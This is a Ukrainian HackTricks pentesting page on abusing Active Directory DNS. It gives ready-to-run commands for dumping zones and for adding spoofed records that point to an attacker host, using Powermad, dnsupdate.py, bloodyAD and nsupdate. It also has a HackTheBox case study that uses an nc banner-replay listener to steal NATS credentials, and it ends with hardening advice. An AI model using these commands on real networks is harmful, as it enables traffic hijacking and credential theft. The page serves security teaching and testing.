# <span class="translation-source-anchor" id="ad-dns-records"></span>Записи DNS AD

{{#include ../../banners/hacktricks-training.md}}

За замовчуванням **будь-який користувач** в Active Directory може **перелічити всі записи DNS** у DNS-зонах домену або лісу, подібно до передавання зони (користувачі можуть перелічувати дочірні об’єкти DNS-зони в середовищі AD).

Інструмент [**adidnsdump**](https://github.com/dirkjanm/adidnsdump) дає змогу **перелічувати** та **експортувати** **усі записи DNS** у зоні для розвідки внутрішніх мереж.<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  У версії adidnsdump 1.4.0 (квітень 2025 року) додано виведення у форматі JSON/Greppable (`--json`), багатопотокове розпізнавання DNS і підтримку TLS 1.2/1.3 під час підключення до LDAPS  

Докладніше: [https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>Створення та змінення записів (підміна ADIDNS)

Оскільки група **Authenticated Users** за замовчуванням має право **Create Child** у DACL зони, будь-який обліковий запис домену (або комп’ютера) може реєструвати додаткові записи. Це можна використати для перехоплення трафіку, примусового ретранслювання NTLM або навіть повної компрометації домену.

### PowerMad / Invoke-DNSUpdate (PowerShell)

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py (Python)

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*(dnsupdate.py входить до складу Impacket версії ≥0.12.0)*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>Поширені примітиви атак

1. **Запис із підстановочним символом** – `*.<zone>` перетворює DNS-сервер AD на засіб відповіді в масштабах усієї організації, подібний до підміни LLMNR/NBNS. Його можна використати для перехоплення NTLM-хешів або їх ретранслювання до LDAP/SMB. (Потрібно вимкнути пошук WINS.)<sup>[[1]](#references)</sup>    
2. **Перехоплення WPAD** – додайте `wpad` (або запис **NS** , що вказує на вузол зловмисника, щоб обійти Global-Query-Block-List) і прозоро проксіюйте вихідні HTTP-запити, щоб збирати облікові дані. Microsoft виправила обходи через підстановочні записи та DNAME (CVE-2018-8320), але **записи NS досі працюють**.<sup>[[1]](#references)</sup>    
3. **Перехоплення застарілого запису** – привласніть IP-адресу, яка раніше належала робочій станції, і пов’язаний із нею запис DNS і далі вказуватиме на цю адресу. Це дає змогу атакувати за допомогою делегування з обмеженнями на основі ресурсів або Shadow Credentials, навіть не торкаючись DNS.    
4. **Підміна DHCP → DNS** – у типовому розгортанні Windows DHCP+DNS неавтентифікований зловмисник у тій самій підмережі може перезаписати будь-який наявний запис A (зокрема записи контролерів домену), надсилаючи підроблені запити DHCP, які запускають динамічні оновлення DNS (Akamai «DDSpoof», 2023).  Це дає змогу здійснити атаку «людина посередині» на Kerberos/LDAP і може призвести до повного захоплення домену.<sup>[[2]](#references)</sup>    
5. **Certifried (CVE-2022-26923)** – змініть `dNSHostName` облікового запису комп’ютера, який контролюєте, зареєструйте відповідний запис A, а потім запросіть сертифікат для цього імені, щоб видати себе за контролер домену. Інструменти на кшталт **Certipy** або **BloodyAD** повністю автоматизують цей процес.  

Запис DNS AD із [серіалізованими даними цільового вузла](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073) може бути частиною умовного ланцюжка ретранслювання: ініціатору потрібні права на створення записів, шлях примусового спонукання цільового комп’ютера до автентифікації під цим іменем і вузол ретранслювання, який приймає отриману автентифікацію. Оцінюйте протокол вузла призначення окремо: підписування SMB на вхідному з’єднанні саме по собі не визначає, чи прийме ретранслювання вузол призначення HTTPS WinRM. Результат може залежати від рівня виправлень, обробки імен, Extended Protection і конфігурації служби.

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>Перехоплення внутрішніх служб через застарілі динамічні записи (розбір випадку NATS)

Коли динамічні оновлення доступні всім автентифікованим користувачам, **назву знятої з реєстрації служби можна повторно зареєструвати й спрямувати на інфраструктуру зловмисника**. У Mirage HTB DC після очищення DNS виявив ім’я хоста `nats-svc.mirage.htb`, тож будь-який користувач із низькими привілеями міг:<sup>[[3]](#references)</sup>

1. **Переконатися, що запис відсутній** , і дізнатися SOA за допомогою `dig`:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **Повторно створити запис** , спрямовуючи його на зовнішній інтерфейс або інтерфейс VPN, який контролює зловмисник:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **Видати себе за незашифровану службу**. Клієнти NATS очікують побачити банер `INFO { ... }` перед надсиланням облікових даних, тож достатньо скопіювати справжній банер із легітимного брокера, щоб викрасти секрети:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

Будь-який клієнт, який визначить підмінену назву, негайно передасть слухачеві свій JSON-фрейм `CONNECT` (зокрема `"user"`/`"pass"`). Запуск офіційного двійкового файла `nats-server -V` на хості зловмисника з вимкненим приховуванням даних у журналах або просте перехоплення сеансу у Wireshark дасть ті самі незашифровані облікові дані, оскільки TLS був необов’язковим.

4. **Використати викрадені облікові дані для подальшого проникнення** — у Mirage викрадений обліковий запис NATS надавав доступ до JetStream, де зберігалися історичні події автентифікації з повторно придатними іменами користувачів і паролями AD.

Ця схема стосується кожної інтегрованої з AD служби, що покладається на незахищене TCP-з’єднання (HTTP API, RPC, MQTT тощо): щойно DNS-запис підмінено, зловмисник стає службою.
Щоб дізнатися про перерахування на боці брокера та роботу зі збереженими повідомленнями, див. [тестування на проникнення NATS / JetStream](../../network-services-pentesting/4222-pentesting-nats.md).

---

## <span class="translation-source-anchor" id="detection--hardening"></span>Виявлення та посилення захисту

* Забороніть **Автентифікованим користувачам** право *створювати всі дочірні об’єкти* у чутливих зонах і делегуйте динамічні оновлення окремому обліковому запису, який використовує DHCP.
* Якщо динамічні оновлення необхідні, налаштуйте для зони режим **Secure-only** і ввімкніть **Name Protection** у DHCP, щоб лише об’єкт комп’ютера-власника міг перезаписувати власний запис.
* Відстежуйте події DNS Server з ідентифікаторами 257/252 (динамічне оновлення), 770 (передавання зони), а також записи LDAP до `CN=MicrosoftDNS,DC=DomainDnsZones`.
* Блокуйте небезпечні назви (`wpad`, `isatap`, `*`) за допомогою навмисно нешкідливого запису або Global Query Block List.
* Оновлюйте сервери DNS — наприклад, вразливості RCE CVE-2024-26224 і CVE-2024-26231 отримали оцінку **CVSS 9.8** і дають змогу здійснювати віддалені атаки на контролери домену.  



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [ADIDNS знову: WPAD, GQBL та інше](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/) (2018 рік, досі основне джерело про атаки з підстановкою масок/WPAD)
- [2] [Підміна DNS-записів через зловживання динамічними оновленнями DNS у DHCP](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp) (грудень 2023 року)
- [3] [HackTheBox Mirage: поєднання витоку даних NFS, зловживання динамічним DNS, викрадення облікових даних NATS, секретів JetStream і Kerberoasting](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [Занурення в зону: дамп DNS Active Directory за допомогою adidnsdump](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
